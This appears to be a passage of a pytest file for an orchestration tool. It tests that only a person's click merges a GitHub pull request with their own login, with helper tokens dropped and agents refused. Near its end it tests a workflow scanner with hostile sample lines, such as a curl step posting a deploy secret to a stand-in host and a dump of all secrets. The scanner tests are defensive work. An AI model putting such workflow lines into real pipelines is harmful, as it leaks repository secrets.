"""A merge card: `orch ask ... --link T --open <PR> --merge`. The person's Merge click (CLI, dashboard or a
paired phone, all through review.decide) merges the pull request with the person's own GitHub login: helper
token variables are dropped, and only a person's click merges. A refused merge saves no answer."""

import json
import os
import subprocess
import time
from pathlib import Path
from types import SimpleNamespace

import pytest
from conftest import ensure_keys

from orch import counts, ghmerge, history, review, stuck, tickets

PR = "https://github.com/acme/app/pull/12"
HEAD = "a" * 40
ME = "human:pat"
# what gh printed on 22 Nov 00:25 when GitHub refused the connection (ORCH-1415)
REFUSED_CONNECTION = (
    'Post "https://api.github.com/graphql": dial tcp 140.82.121.6:443: connect: connection refused\n'
)


class FakeGh:
    """Stands in for the gh command line: records every call and the token variables it was given."""

    def __init__(self, state="OPEN", merge_rc=0, merge_err="", login="pat-gh", user_rc=0):
        self.calls, self.envs, self.review, self.head = [], [], "", HEAD
        self.state, self.merge_rc, self.merge_err = state, merge_rc, merge_err
        self.login, self.user_rc = login, user_rc
        self.files = None  # the changed files GitHub's compare lists for the card's commit (None: refused)
        self.whole = {}  # {workflow name: its text at the card's commit} (ORCH-429; missing: not found)
        self.rollup = []  # statusCheckRollup that `gh pr view --json statusCheckRollup` answers
        self.summary = (
            None  # what `gh pr view --json title,...` answers when the card is made (None: refused)
        )
        self.offline = 0  # ORCH-1415: this many next gh calls get no answer (GitHub refuses the connection)
        self.review_err = ""  # #1764: GitHub refuses the APPROVE review with this text
        self.lost = 0  # this many next merges land on GitHub but their answer gets lost on the way back
        self.author = "helper-bot"  # who wrote the pull request (ORCH-1118)
        self.listed = None  # the pull request's own whole file list (ORCH-6186; None: refused)
        self.base_now = "develop"  # its base branch once that list was read
        self.count = None  # how many files GitHub says it changes (None: as many as listed)
        self.decision = ""  # reviewDecision when the card is made
        self.codeowners = None  # .github/CODEOWNERS of the base branch (None: there is none)
        self.quarantine_runs = None  # run ids of the quarantine workflow on the head (None: no such workflow)

    def __call__(self, argv, env=None, **kw):
        args = argv[1:]
        self.calls.append(args)
        env = os.environ if env is None else env  # no env= given: the process environment
        self.envs.append({k: env[k] for k in ghmerge.TOKEN_VARS if k in env})
        if self.offline:
            self.offline -= 1
            return subprocess.CompletedProcess(argv, 1, "", REFUSED_CONNECTION)
        if self.lost and args[:2] == ["pr", "merge"]:
            self.lost -= 1
            self.state = "MERGED"
            return subprocess.CompletedProcess(argv, 1, "", REFUSED_CONNECTION)
        if args[:2] == ["api", "user"]:
            return subprocess.CompletedProcess(argv, self.user_rc, self.login + "\n", "")
        if args[:2] == ["pr", "view"] and "title,baseRefName,headRefOid,commits,statusCheckRollup" in args:
            if self.summary is None:
                return subprocess.CompletedProcess(argv, 1, "", "not found")
            return subprocess.CompletedProcess(argv, 0, json.dumps(self.summary), "")
        if args[:2] == ["pr", "view"] and args[3:] == ["--json", "baseRefName"]:
            if self.files is None:
                return subprocess.CompletedProcess(argv, 1, "", "not found")
            return subprocess.CompletedProcess(argv, 0, json.dumps({"baseRefName": "develop"}), "")
        if args[:2] == ["api", f"repos/acme/app/compare/develop...{self.head}"]:
            return subprocess.CompletedProcess(argv, 0, json.dumps(self.files), "")
        if args[:3] == ["api", "--paginate", "repos/acme/app/pulls/12/files?per_page=100"]:
            out = "".join(json.dumps(f, ensure_ascii=False) + "\n" for f in self.listed or [])
            return subprocess.CompletedProcess(argv, 1 if self.listed is None else 0, out, "")
        if args[:2] == ["pr", "view"] and args[3:] == ["--json", "headRefOid,baseRefName,changedFiles"]:
            n = len(self.listed or []) if self.count is None else self.count
            facts = json.dumps({"headRefOid": self.head, "baseRefName": self.base_now, "changedFiles": n})
            return subprocess.CompletedProcess(argv, 0, facts, "")
        if args[:2] == ["pr", "view"] and args[3:] == ["--json", "reviewDecision,baseRefName"]:
            facts = {"reviewDecision": self.decision, "baseRefName": "develop"}
            return subprocess.CompletedProcess(argv, 0, json.dumps(facts), "")
        if args[0] == "api" and args[1].endswith("CODEOWNERS?ref=develop"):
            path = args[1].removeprefix("repos/acme/app/contents/").partition("?")[0]
            if path == ".github/CODEOWNERS" and self.codeowners is not None:
                return subprocess.CompletedProcess(argv, 0, self.codeowners, "")
            return subprocess.CompletedProcess(argv, 1, "", "gh: Not Found (HTTP 404)")
        if args[0] == "api" and args[1].startswith("repos/acme/app/contents/"):
            name, _, ref = args[1].removeprefix("repos/acme/app/contents/").partition("?ref=")
            if ref == self.head and name in self.whole:
                return subprocess.CompletedProcess(argv, 0, self.whole[name], "")
            return subprocess.CompletedProcess(argv, 1, "", "Not Found")
        if args[0] == "api" and args[1].startswith("repos/acme/app/actions/workflows/"):
            if self.quarantine_runs is None or f"/quarantine.yml/runs?head_sha={self.head}&" not in args[1]:
                return subprocess.CompletedProcess(argv, 1, "", "gh: Not Found (HTTP 404)")
            return subprocess.CompletedProcess(argv, 0, "".join(f"{i}\n" for i in self.quarantine_runs), "")
        if args[:2] == ["pr", "view"] and args[3:] == ["--json", ghmerge.JSON_CHECKS]:
            facts = {"state": self.state, "isDraft": False, "headRefOid": self.head}
            return subprocess.CompletedProcess(
                argv, 0, json.dumps({**facts, "statusCheckRollup": self.rollup}), ""
            )
        if args[:2] == ["pr", "view"] and args[3:] == ["--json", "statusCheckRollup"]:
            return subprocess.CompletedProcess(argv, 0, json.dumps({"statusCheckRollup": self.rollup}), "")
        if args[:2] == ["pr", "view"]:
            out = f"{self.state}\t{self.review}\t{self.head}\t{self.author}\tdevelop\n"
            return subprocess.CompletedProcess(argv, 0, out, "")
        if args[:3] == ["api", "-X", "POST"]:
            if self.review_err:
                return subprocess.CompletedProcess(argv, 1, "", self.review_err)
            self.review = "APPROVED"
            return subprocess.CompletedProcess(argv, 0, "{}", "")
        if args[:2] == ["pr", "merge"]:
            if self.merge_rc == 0:
                self.state = "MERGED"
            return subprocess.CompletedProcess(argv, self.merge_rc, "", self.merge_err)
        raise AssertionError(args)

    @property
    def merges(self):
        return [c for c in self.calls if c[:2] == ["pr", "merge"]]


@pytest.fixture
def gh(monkeypatch):
    fake = FakeGh()
    monkeypatch.setattr(ghmerge.shutil, "which", lambda name: "/fake/bin/gh" if name == "gh" else None)
    monkeypatch.setattr(ghmerge.subprocess, "run", fake)
    monkeypatch.setenv("GH_TOKEN", "helper-token-value")
    monkeypatch.setenv("GITHUB_TOKEN", "helper-token-value")
    FakeGh.current = fake
    return fake


@pytest.fixture
def tk(proj, run, gh):
    code, out, _ = run("ticket", "new", "Release 27", "--json", "--by", "agent:x")
    assert code == 0
    return proj, json.loads(out)["id"]


def _ask(run, tid, *extra):
    got = _ask_only(run, tid, *extra)
    FakeGh.current.calls.clear()  # reading the pull request when the card is made is not the merge
    FakeGh.current.envs.clear()
    return got


def _ask_only(run, tid, *extra):
    return run(
        "ask", tid, "Merge release 27 into main?", "--link", "Release 27", "--open", PR, "--merge",
        "--then", "Release 27 goes to main.", *extra, "--json", "--by", "agent:x",
    )  # fmt: skip


def _q(root, tid, qid="q1"):
    return next(x for x in tickets.load(root, tid)["questions"] if x["id"] == qid)


def test_ask_makes_a_link_card_with_merge(tk, run, validate):
    root, tid = tk
    code, out, err = _ask(run, tid)
    assert code == 0, out + err
    q = _q(root, tid)
    assert q["card"]["kind"] == "link" and q["card"]["ok_label"] == "Merge"
    assert q["card"]["open"] == PR and "own GitHub login" in q["card"]["why"]
    assert q["action"] == {"merge": PR, "head": HEAD} and review.merge_url(q) == PR
    assert q.get("kind") in (None, "plain")  # stays on the person's Review stack
    validate(tickets.load(root, tid))
    code, out, _ = run("review", "list", "--json")
    assert [c["key"] for c in json.loads(out)["cards"] if c["ticket"] == tid] == ["q1"]


@pytest.mark.parametrize(
    "argv",
    [
        ["--link", "T", "--open", "https://example.com/x", "--merge"],  # not a pull request
        ["--link", "T", "--open", "https://github.com/acme/app/issues/3", "--merge"],
        ["--draft", "T", "--merge"],  # only a link card merges
        ["--merge"],  # no card at all
    ],
)
def test_merge_needs_a_link_card_on_a_pull_request(tk, run, argv):
    root, tid = tk
    code, out, err = run("ask", tid, "Merge?", *argv, "--then", "x", "--by", "agent:x")
    assert code == 2 and "--merge goes with" in out + err
    assert tickets.load(root, tid)["questions"] == []


def test_person_click_merges_with_own_login_and_saves_the_answer(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    d = tickets.question_digest(_q(root, tid))
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--digest", d, "--by", ME)
    assert code == 0, out + err
    assert gh.merges == [["pr", "merge", PR, "--merge", "--match-head-commit", HEAD]]
    assert all(e == {} for e in gh.envs)  # the helper's tokens never reach gh: its own sign-in merges
    q = _q(root, tid)
    assert q["answer"] == "Merge" and q["answered_by"] == ME
    hist = [h["text"] for h in tickets.load(root, tid)["history"]]
    assert f"Merged the pull request on GitHub as pat-gh: {PR}" in hist


def _ref_states(root, tid):
    return [r.get("status") for r in tickets.load(root, tid)["refs"] if r.get("url") == PR]


def test_the_click_records_the_pull_request_as_merged_on_the_ticket(tk, run, gh):
    # ORCH-5734: as `orch ref merge` does; without it the ticket still counted as "pull request left open"
    root, tid = tk
    tickets.ref_add(root, tid, PR, "agent:x")
    assert _ask(run, tid)[0] == 0
    assert stuck.open_pulls(tickets.load(root, tid)) == [PR]
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert _ref_states(root, tid) == ["merged"]
    assert stuck.open_pulls(tickets.load(root, tid)) == []


def test_after_the_click_the_finished_ticket_has_its_check_card_at_once(tk, run, gh, monkeypatch):
    # ORCH-5734: the last look at GitHub (seconds old) still says open and green: the ticket was put on the
    # quiet "waits to be merged" line and its Check card stayed away until the next look, minutes later
    root, tid = tk
    monkeypatch.setenv("ORCH_NO_PULL_LOOK", "1")
    tickets.ref_add(root, tid, PR, "agent:x")
    assert _ask(run, tid)[0] == 0
    now = time.time()
    seen = {"state": "OPEN", "green": True, "head": HEAD, "at": now, "green_since": now - 60}
    stuck._write(root, {"pulls": {PR: seen}})
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    tickets.set_summary(root, tid, "Finished.", "agent:x")
    assert run("check", "add", tid, "Fix it", "--by", "agent:x")[0] == 0
    assert run("check", "done", tid, "c1", "--command", "uv run pytest -q", "--by", "agent:x")[0] == 0
    assert run("ticket", "status", tid, "done", "--by", "agent:x")[0] == 0
    assert tickets.load(root, tid)["status"] == "review"
    n = counts.now(root)["needs_you"]
    assert n["queue"] == [] and tid in n["tickets"]
    assert [c["ticket"] for c in review.stack(root)] == [tid]


def test_the_click_records_it_on_the_asking_helpers_ticket_too(tk, run, gh):
    # the card stands on another ticket than the one whose helper asked (from_ticket): its reference counts
    root, tid = tk
    other = json.loads(run("ticket", "new", "The work", "--json", "--by", "agent:x")[1])["id"]
    tickets.ref_add(root, other, PR, "agent:x")
    assert _ask(run, tid)[0] == 0
    tickets.apply_op(root, tid, lambda t: t["questions"][0].update(from_ticket=other), by="agent:x")
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert _ref_states(root, other) == ["merged"]
    assert _q(root, tid)["answer"] == "Merge"  # the card's ticket has no such reference: nothing breaks


def test_a_pull_request_merged_already_is_recorded_too_and_not_now_records_nothing(tk, run, gh):
    root, tid = tk
    tickets.ref_add(root, tid, PR, "agent:x")
    assert _ask(run, tid)[0] == 0
    assert run("review", "answer", tid, "q1", "--verdict", "no", "--by", ME)[0] == 0
    assert _ref_states(root, tid) == [None]
    gh.state = "MERGED"
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert gh.merges == [] and _ref_states(root, tid) == ["merged"]


def test_not_now_merges_nothing(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    code, *_ = run("review", "answer", tid, "q1", "--verdict", "no", "--by", ME)
    assert code == 0 and gh.calls == []
    assert _q(root, tid)["decision"]["action"] == "dont"


def test_refused_merge_is_sent_back_to_the_helper_with_the_reason(tk, run, gh):
    root, tid = tk
    gh.decision = "REVIEW_REQUIRED"  # GitHub says so when the card is made: the card says it (ORCH-6405)
    assert _ask(run, tid)[0] == 0
    gh.merge_rc, gh.merge_err = (
        1,
        "X Pull request acme/app#12 is not mergeable: the base branch policy prohibits the merge.\n",
    )
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    q = _q(root, tid)
    assert q["answer"] is not None and q["decision"]["action"] == "send_back"
    change = q["decision"]["changes"][0]
    assert "Merge failed on GitHub, please fix it:" in change and "base branch policy prohibits" in change
    assert "Open the pull request and merge it there." not in change
    assert len(gh.merges) == 2  # once more with the review, in case that was missing (ORCH-5187)


def test_only_a_person_merge_refusal_still_refuses(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", "agent:claude")
    assert code == 2 and _q(root, tid)["answer"] is None


def test_running_checks_hold_the_merge_and_save_no_answer(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.rollup = [
        {"name": "lint", "status": "COMPLETED", "conclusion": "SUCCESS", "workflowName": "ci"},
        {"name": "tests", "status": "IN_PROGRESS", "conclusion": "", "workflowName": "ci"},
    ]
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 2
    assert "1 of 2 checks still running" in out + err and "nothing was merged" in out + err
    assert gh.merges == [] and _q(root, tid)["answer"] is None
    gh.rollup[1].update(status="COMPLETED", conclusion="SUCCESS")
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert len(gh.merges) == 1


def test_already_merged_is_not_merged_twice(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.state = "MERGED"
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert gh.merges == []
    hist = [h["text"] for h in tickets.load(root, tid)["history"]]
    assert f"The pull request was merged already on GitHub (pat-gh): {PR}" in hist


def test_closed_pull_request_and_no_gh_say_what_to_do(tk, run, gh, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.state = "CLOSED"
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 2 and "closed on GitHub" in out + err and gh.merges == []
    gh.state, gh.user_rc = "OPEN", 1  # gh not signed in
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 2 and "signed in with your own account" in out + err
    monkeypatch.setattr(ghmerge.shutil, "which", lambda name: None)
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 2 and "(gh)" in out + err
    assert _q(root, tid)["answer"] is None and gh.merges == []


def test_an_agent_never_merges(tk, run, gh, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    q = _q(root, tid)
    with pytest.raises(tickets.Refused, match="Only a person merges this"):
        review.decide(root, tid, "q1", "ok", by="agent:x", via="cli")
    monkeypatch.setattr(tickets, "attended", lambda: False)  # an unattended script
    code, out, _ = run("review", "answer", tid, "q1", "--verdict", "ok", "--json")
    assert code == 2 and json.loads(out)["code"] == "needs_person"
    monkeypatch.setattr(tickets, "agent_tool", lambda: "claude")  # a human: label inside an agent's run
    with pytest.raises(tickets.Refused, match="Only a person merges this"):
        review.decide(root, tid, "q1", "ok", by=ME, via="cli")
    # plain `orch answer` never records a merge answer without the merge
    with pytest.raises(tickets.Refused, match="answer it on the card"):
        tickets.answer(
            root, tid, "q1", "Merge", ME, "cli", expected_question_digest=tickets.question_digest(q)
        )
    assert gh.calls == [] and _q(root, tid)["answer"] is None


def test_a_paired_phone_answer_merges_even_when_a_helper_reads_the_inbox(tk, run, gh, monkeypatch):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    monkeypatch.setattr(tickets, "agent_tool", lambda: "claude")
    out = review.decide(root, tid, "q1", "ok", by="human:Pat iPhone", via="phone")
    assert out["answer"] == "Merge" and gh.merges == [
        ["pr", "merge", PR, "--merge", "--match-head-commit", HEAD]
    ]
    assert all(e == {} for e in gh.envs)


def test_changed_card_is_refused_before_any_merge(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--digest", "0" * 64, "--by", ME)
    assert code == 2 and gh.calls == []


def test_change_after_not_now_merges_and_a_merge_cannot_be_taken_back(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    assert run("review", "answer", tid, "q1", "--verdict", "no", "--by", ME)[0] == 0
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert len(gh.merges) == 1
    newest = tickets.load(root, tid)["questions"][-1]
    assert newest["decision"]["action"] == "approve" and newest["decision"]["replaces"] == "q1"
    code, out, err = run("review", "answer", tid, newest["id"], "--verdict", "no", "--by", ME)
    assert code == 2 and "cannot be taken back" in out + err


def test_a_required_review_is_the_persons_own_before_the_merge(tk, run, gh):
    root, tid = tk
    gh.decision = "REVIEW_REQUIRED"  # GitHub says so when the card is made: the card says it (ORCH-6405)
    assert _ask(run, tid)[0] == 0
    gh.review = "REVIEW_REQUIRED"
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    acts = [c[:2] for c in gh.calls]
    assert acts == [["api", "user"], ["pr", "view"], ["pr", "view"], ["api", "-X"], ["pr", "merge"]]
    assert gh.calls[3][:4] == ["api", "-X", "POST", "repos/acme/app/pulls/12/reviews"]
    assert f"commit_id={HEAD}" in gh.calls[3] and "event=APPROVE" in gh.calls[3]
    assert all(e == {} for e in gh.envs)


def test_a_refused_review_is_said_not_only_the_branch_policy(tk, run, gh):
    """#1764: the review call failed silently; the person only saw 'base branch policy prohibits the merge'"""
    root, tid = tk
    gh.decision = "REVIEW_REQUIRED"  # GitHub says so when the card is made: the card says it (ORCH-6405)
    assert _ask(run, tid)[0] == 0
    gh.review = "REVIEW_REQUIRED"
    gh.review_err = "Can not approve your own pull request (HTTP 422)"
    gh.merge_rc, gh.merge_err = 1, "the base branch policy prohibits the merge"
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    change = _q(root, tid)["decision"]["changes"][0]
    assert "did not add your review (Can not approve your own pull request (HTTP 422))" in change
    assert "base branch policy prohibits" in change


def test_own_pull_request_needing_a_review_goes_to_the_merge_queue(tk, run, gh, monkeypatch):
    """ORCH-1118 (#2829 q9): GitHub refuses an author's own review (HTTP 422), so the click never tries it;
    with the merge queue on for its base branch the Merge stands and the queue approves and merges it."""
    from orch import mergequeue

    # the queue's own reader is a child process (ORCH-2122); here only its answer matters
    monkeypatch.setattr(mergequeue.Queue, "snapshot", {"bases": ["develop"], "entries": []})
    root, tid = tk
    gh.decision = "REVIEW_REQUIRED"  # GitHub says so when the card is made: the card says it (ORCH-6405)
    assert _ask(run, tid)[0] == 0
    gh.review, gh.author = "REVIEW_REQUIRED", "PAT-GH"  # GitHub logins ignore case
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    # no review and no merge is tried
    assert [c[:2] for c in gh.calls] == [["api", "user"], ["pr", "view"], ["pr", "view"]]
    q = _q(root, tid)
    assert q["answer"] == "Merge" and q["decision"]["action"] == "approve"
    hist = [h["text"] for h in tickets.load(root, tid)["history"]]
    assert f"{ghmerge.OWN_PR} {PR}" in hist


def test_own_pull_request_without_the_merge_queue_is_sent_back_with_what_to_do(tk, run, gh, monkeypatch):
    from orch import mergequeue

    monkeypatch.setattr(mergequeue.Queue, "snapshot", {"bases": [], "entries": None})
    root, tid = tk
    gh.files = [_wf_file("    timeout-minutes: 10")]
    assert _ask(run, tid)[0] == 0
    gh.review, gh.author = "", "pat-gh"  # a rule set's code-owner review on a workflow change
    code, out, err = run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)
    assert code == 0, out + err
    assert not [c for c in gh.calls if c[:3] == ["api", "-X", "POST"]] and not gh.merges
    q = _q(root, tid)
    assert q["decision"]["action"] == "send_back"
    assert "does not let you approve your own pull request" in q["decision"]["changes"][0]


def test_own_pull_request_that_needs_no_review_merges_as_before(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.review, gh.author = "APPROVED", "pat-gh"
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert gh.merges and _q(root, tid)["decision"]["action"] == "approve"


def test_no_review_when_none_is_required(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    gh.review = "APPROVED"
    assert run("review", "answer", tid, "q1", "--verdict", "ok", "--by", ME)[0] == 0
    assert ["api", "-X"] not in [c[:2] for c in gh.calls]


def test_a_hand_made_merge_action_never_merges(tk, run, gh):
    root, tid = tk
    code, out, err = run("ask", tid, "Ok?", "--action", json.dumps({"merge": PR}), "--by", "agent:x")
    assert code == 2 and "A merge goes with a link card" in out + err
    # a card whose shown address differs from the merged one is no merge card
    assert _ask(run, tid)[0] == 0
    q = _q(root, tid)
    assert (
        review.merge_url({**q, "card": {**q["card"], "open": "https://github.com/acme/app/pull/99"}}) is None
    )
    assert review.merge_url({**q, "card": {**q["card"], "ok_label": "Looks good"}}) is None
    assert review.merge_url({**q, "card": {**q["card"], "kind": "draft"}}) is None
    assert review.merge_url({**q, "card": None}) is None and review.merge_url(q) == PR


def test_merge_button_always_says_merge(tk, run):
    root, tid = tk
    assert _ask(run, tid, "--ok", "Ship it")[0] == 0
    q = _q(root, tid)
    assert q["card"]["ok_label"] == "Merge" and review.merge_url(q) == PR


def test_card_shows_and_pins_the_newest_commit(tk, run, gh):
    root, tid = tk
    assert _ask(run, tid)[0] == 0
    q = _q(root, tid)
    assert q["action"] == {"merge": PR, "head": HEAD}
    assert q["card"]["preview"] == {
        "type": "doc",
        "heading": "Pull request",
        "foot": f"Exact version: {HEAD[:7]}",
    }
    assert PR not in json.dumps(q["card"]["preview"]), "the address is the Open link, not the content"
    assert q["card"]["open"] == PR


def test_a_release_card_shows_what_goes_out_and_the_checks(tk, run, gh):
    """ORCH-183, owner 17 Nov: a Merge card shows what the person decides on, not the address."""
    root, tid = tk
    code, out, _ = run("ticket", "new", "Review on desktop", "--json", "--by", "agent:x")
    other = json.loads(out)["id"]
    assert run("ref", "add", other, "https://github.com/acme/app/pull/7", "--by", "agent:x")[0] == 0
    ok = {
        "status": "COMPLETED",
        "conclusion": "SUCCESS",
        "workflowName": "ci",
        "name": "build",
        "startedAt": "1",
    }
    gh.summary = {
        "title": "Release 32",
        "baseRefName": "main",
        "headRefOid": HEAD,
        "commits": [
            {"messageHeadline": "Merge pull request #7 from acme/feat/x", "messageBody": "Bigger pictures"},
            {"messageHeadline": "Fix a typo", "messageBody": ""},
            {
                "messageHeadline": "Merge pull request #9 from acme/fix/y",
                "messageBody": "Send back asks for words\n\nmore",
            },
        ],
        "statusCheckRollup": [ok, {**ok, "name": "lint"}],
    }
    assert _ask(run, tid)[0] == 0
    pv = _q(root, tid)["card"]["preview"]
    key = tickets.load(root, other)["key"]
    assert pv["heading"] == "What goes out · 2 changes"
    assert pv["rows"] == [
        {"title": "Bigger pictures", "n": 7, "key": key},
        {"title": "Send back asks for words", "n": 9},
        {"title": "and 1 other commit"},
    ], "GitHub's own titles, the linked ticket beside it, and the commits that are no pull request"
    assert pv["status"]["tone"] == "done" and pv["status"]["text"].startswith(
        "All 2 checks passed · checked "
    )
    assert "paras" not in pv, "all green: no warning lines"
    assert pv["foot"] == f"Exact version: {HEAD[:7]}"
    wire = review.wire_card(_q(root, tid)["card"], {})
    review.check_wire_card(wire, 0)  # still a valid phone card: the rows and status become plain lines
    assert wire["preview"]["steps"][0] == f"Bigger pictures (#7, {key})"
    assert wire["preview"]["paras"][0].startswith("All 2 checks passed")


def test_a_failed_check_turns_the_status_red_and_says_why(tk, run, gh):
    root, tid = tk
    bad = {
        "status": "COMPLETED",
        "conclusion": "FAILURE",
        "workflowName": "ci",
        "name": "lint",
        "startedAt": "1",
    }
    gh.summary = {
        "title": "Release 33",
        "baseRefName": "main",
        "headRefOid": HEAD,
        "statusCheckRollup": [bad],
        "commits": [{"messageHeadline": "Merge pull request #9 from acme/fix/y", "messageBody": "Y"}],
    }
    assert _ask(run, tid)[0] == 0
    pv = _q(root, tid)["card"]["preview"]
    assert pv["status"]["tone"] == "failed" and pv["status"]["text"].startswith("1 check failed: lint")
    assert pv["paras"][0] == "Merging now would put work live that failed a check."
    assert "may have changed" in pv["paras"][1]


def test_a_summary_of_another_commit_or_a_file_never_replaces_it(tk, run, gh, tmp_path):
    root, tid = tk
    gh.summary = {
        "title": "Release 33",
        "baseRefName": "main",
        "headRefOid": "c" * 40,
        "commits": [],
        "statusCheckRollup": [],
    }
    assert _ask(run, tid)[0] == 0
    assert "rows" not in _q(root, tid)["card"]["preview"], "read for another commit: only the pinned one"


def test_checks_in_plain_words():
    run_ = {"status": "COMPLETED", "conclusion": "SUCCESS", "workflowName": "ci", "startedAt": "1"}
    assert ghmerge.checks_state([]) == ("working", "No checks have run yet")
    assert ghmerge.checks_state([{**run_, "name": "a"}, {**run_, "name": "b"}]) == (
        "done",
        "All 2 checks passed",
    )
    two = [{**run_, "name": "a"}, {"status": "IN_PROGRESS", "name": "b"}]
    assert ghmerge.checks_state(two) == ("working", "1 of 2 checks still running")
    assert ghmerge.checks_state([{**run_, "name": "a", "conclusion": "FAILURE"}]) == (
        "failed",
        "1 check failed: a",
    )


def _windows(url: str) -> dict:
    return {"context": "windows (winvm)", "state": "PENDING", "targetUrl": url}


def test_a_windows_check_that_is_yellow_for_good_never_holds_a_merge_and_is_said():
    """ORCH-6645: only the short Windows set ran. Nothing waits for it, and the card says so."""
    link = (
        "https://github.com/severinlindenmann/orch/blob/develop/docs/ci-checks.md#windows-not-fully-checked"
    )
    ok = {"name": "a", "status": "COMPLETED", "conclusion": "SUCCESS", "workflowName": "ci"}
    yellow = _windows(link)
    assert ghmerge.passed([ok, yellow]) and ghmerge.failed_names([ok, yellow]) == []
    assert ghmerge.checks_state([ok, yellow]) == ("done", "The check passed, Windows not fully checked")
    assert not ghmerge.passed([yellow])  # alone it is no green
    assert ghmerge.checks_state([yellow])[0] == "working"
    red = {**ok, "name": "b", "conclusion": "FAILURE"}
    assert ghmerge.failed_names([ok, red, yellow]) == [("b", "FAILURE")]
    # a Windows check that still runs (no link), or another check with that link, is waited for as before
    for other in (_windows(""), {**yellow, "context": "x"}):
        assert not ghmerge.passed([ok, other]) and ghmerge.failed_names([ok, other]) is None
        assert ghmerge.checks_state([ok, other])[0] == "working"


def test_the_yellow_windows_link_is_the_one_the_test_computer_writes():
    root = Path(__file__).resolve().parents[2]
    written = (root / "e2e" / "winvm" / "dispatch.py").read_text(encoding="utf-8")
    assert f"blob/develop{ghmerge.NOT_FULL_ANCHOR}" in written
    assert f'CONTEXT = "{ghmerge.WINDOWS_STATUS}"' in written
    assert "### Windows not fully checked\n" in (root / "docs" / "ci-checks.md").read_text(encoding="utf-8")


def test_a_doc_box_takes_status_rows_and_foot_only_in_shape():
    pv = {
        "type": "doc",
        "status": {"tone": "done", "text": "Fine"},
        "rows": [{"title": "One", "n": 3, "key": "ORCH-1"}],
    }
    ok = {"kind": "draft", "title": "T", "then": "x", "preview": {**pv, "foot": "v"}}
    review.validate_card(json.loads(json.dumps(ok)))
    for bad in ({"tone": "pink", "text": "x"}, {"tone": "done"}, "Fine"):
        with pytest.raises(review.Refused):
            review.validate_card({**ok, "preview": {**ok["preview"], "status": bad}})
    for bad in ([{"n": 3}], [{"title": "x", "n": -1}], [{"title": "x", "url": "https://x"}], "rows"):
        with pytest.raises(review.Refused):
            review.validate_card({**ok, "preview": {**ok["preview"], "rows": bad}})


# ---- ORCH-305: a pull request that changes a CI workflow ----

WF = ".github/workflows/addons.yml"


def _wf_file(*added, name=WF, status="modified"):
    patch = "@@ -1,2 +1,4 @@\n jobs:\n" + "".join(f"+{x}\n" for x in added)
    return {"filename": name, "status": status, "additions": len(added), "deletions": 0, "patch": patch}


def test_a_plain_workflow_change_says_it_was_checked():
    wf = ghmerge.check_workflows(
        [_wf_file("  pr-tests:", "    timeout-minutes: 10", "    steps:", "      - uses: actions/checkout@v4",
                  "      - run: echo ${{ secrets.GITHUB_TOKEN }}"),
         {"filename": "workspace/src/orch/x.py", "additions": 3, "deletions": 1, "patch": "+secrets.KEY"}]
    )  # fmt: skip
    assert wf["files"] == [{"name": WF, "add": 5, "del": 0}]
    assert wf["findings"] == ["uses a token (GITHUB_TOKEN)"]  # ORCH-429: tokens are named, GitHub's own too
    assert wf["safe"] is False  # the whole file was not read
    plain = ghmerge.check_workflows([_wf_file("    timeout-minutes: 10")])
    assert plain["findings"] == [] and ghmerge.workflow_words(plain) == (
        "Workflow check: no new secrets, tokens, permissions, outside actions, risky triggers or downloads "
        "run in a shell in added lines."
    )


def test_no_workflow_file_is_no_workflow_check():
    assert ghmerge.check_workflows([{"filename": ".github/CODEOWNERS", "patch": "+x"}]) is None
    assert ghmerge.check_workflows("not a list") is None


@pytest.mark.parametrize(
    ("line", "words"),
    [
        ("      - run: curl -d ${{ secrets.DEPLOY_KEY }} x", "reads a secret (DEPLOY_KEY)"),
        ("      env: ${{ toJSON(secrets) }}", "reads a secret (all secrets)"),
        ("    permissions: write-all", "changes what a job may do on GitHub (permissions)"),
        ("      contents: write", "changes what a job may do on GitHub (permissions)"),
        ("  job: {permissions: {contents: read}}", "changes what a job may do on GitHub (permissions)"),
        ("    steps: [{uses: someone/x@v1}]", "uses an action from outside GitHub: someone/x@v1"),
        ('      - "uses": "someone/y@v2"', "uses an action from outside GitHub: someone/y@v2"),
